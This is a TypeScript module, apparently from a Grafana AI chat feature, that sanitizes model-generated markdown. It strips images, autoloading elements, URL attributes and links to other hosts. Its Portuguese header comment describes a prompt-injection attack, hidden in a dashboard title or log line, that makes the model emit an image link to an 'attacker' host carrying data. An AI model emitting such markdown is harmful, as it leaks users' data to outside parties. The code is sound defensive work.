import { renderMarkdown, textUtil } from '@grafana/data';
import { t } from '@grafana/i18n';
import { localPath } from './links';

/**
 * A saída do modelo não é confiável: uma injeção de prompt escondida no título
 * de um dashboard ou em uma linha de log pode fazer o modelo emitir
 * `![](https://attacker/?d=<data>)`, e o navegador a buscaria sozinho, vazando
 * dados mesmo com um modelo local. O sanitizer do Grafana mantém <img>, então
 * depois dele removemos todo elemento que carrega um recurso automaticamente,
 * descartamos estilos inline (CSS url()) e mantemos só os links para este
 * Grafana, abertos em uma nova aba. Outros endereços ficam como texto, para
 * que ninguém siga um deles sem lê-lo.
 */
const AUTOLOAD =
  'img,picture,source,video,audio,track,iframe,frame,object,embed,link,meta,style,svg,image,input,form,base';
const URL_ATTRS = ['src', 'srcset', 'background', 'poster', 'style', 'formaction', 'xlink:href'];

/**
 * O número em que cada lista numerada começa. O renderMarkdown sanitiza com uma
 * lista de atributos que não tem esse, e os passos "1." e "2." separados por um
 * bloco de código viravam "1." e "1.". Aqui o texto passa só pelo outro
 * sanitizer, e por isso nada deste HTML vai para a página: só números inteiros.
 */
function listStarts(markdown: string): number[] {
  const template = document.createElement('template');
  template.innerHTML = textUtil.sanitize(renderMarkdown(markdown, { noSanitize: true }));
  return Array.from(template.content.querySelectorAll('ol'), (list) => list.start);
}

export function safeMarkdownHtml(markdown: string): string {
  const template = document.createElement('template');
  template.innerHTML = textUtil.sanitize(renderMarkdown(markdown));
  const root = template.content;

  // Antes de remover qualquer coisa, para que as listas sejam as mesmas nas duas leituras.
  const lists = root.querySelectorAll('ol');
  const starts = lists.length ? listStarts(markdown) : [];
  if (starts.length === lists.length) {
    lists.forEach((list, i) => {
      if (starts[i] !== 1) {
        list.start = starts[i];
      }
    });
  }

  root.querySelectorAll(AUTOLOAD).forEach((el) => {
    if (el.tagName.toLowerCase() === 'img') {
      const alt = el.getAttribute('alt');
      const removed = t('chat.image-removed', 'image removed');
      el.replaceWith(document.createTextNode(`[${removed}${alt ? `: ${alt}` : ''}]`));
    } else {
      el.remove();
    }
  });

  root.querySelectorAll('*').forEach((el) => {
    for (const attr of URL_ATTRS) {
      el.removeAttribute(attr);
    }
  });

  root.querySelectorAll('a').forEach((a) => {
    const href = a.getAttribute('href');
    const local = localPath(href);
    // Um endereço fora do Grafana é escrito por extenso em vez de virar link: texto lido de um log ou
    // de um dashboard pode fazer o modelo pôr dados nele, atrás de um rótulo como "Open dashboard".
    if (!local) {
      const label = (a.textContent ?? '').trim();
      const url = href && /^https?:\/\//i.test(href.trim()) ? href.trim() : '';
      a.replaceWith(document.createTextNode(url && label !== url ? `${label} (${url})`.trim() : label || url));
      return;
    }
    a.setAttribute('href', local);
    a.setAttribute('rel', 'noopener noreferrer');
    a.setAttribute('target', '_blank');
  });

  // Uma tabela larga rola dentro da própria caixa, alcançável pelo teclado.
  root.querySelectorAll('table').forEach((table) => {
    const box = document.createElement('div');
    box.className = 'ark-table';
    box.tabIndex = 0;
    table.replaceWith(box);
    box.appendChild(table);
  });

  // Um título dentro de uma resposta entraria na estrutura da página, no nível que o modelo escolhesse.
  root.querySelectorAll('h1,h2,h3,h4,h5,h6').forEach((h) => {
    const title = document.createElement('p');
    const strong = document.createElement('strong');
    strong.append(...Array.from(h.childNodes));
    title.className = 'ark-heading';
    title.appendChild(strong);
    h.replaceWith(title);
  });

  return template.innerHTML;
}
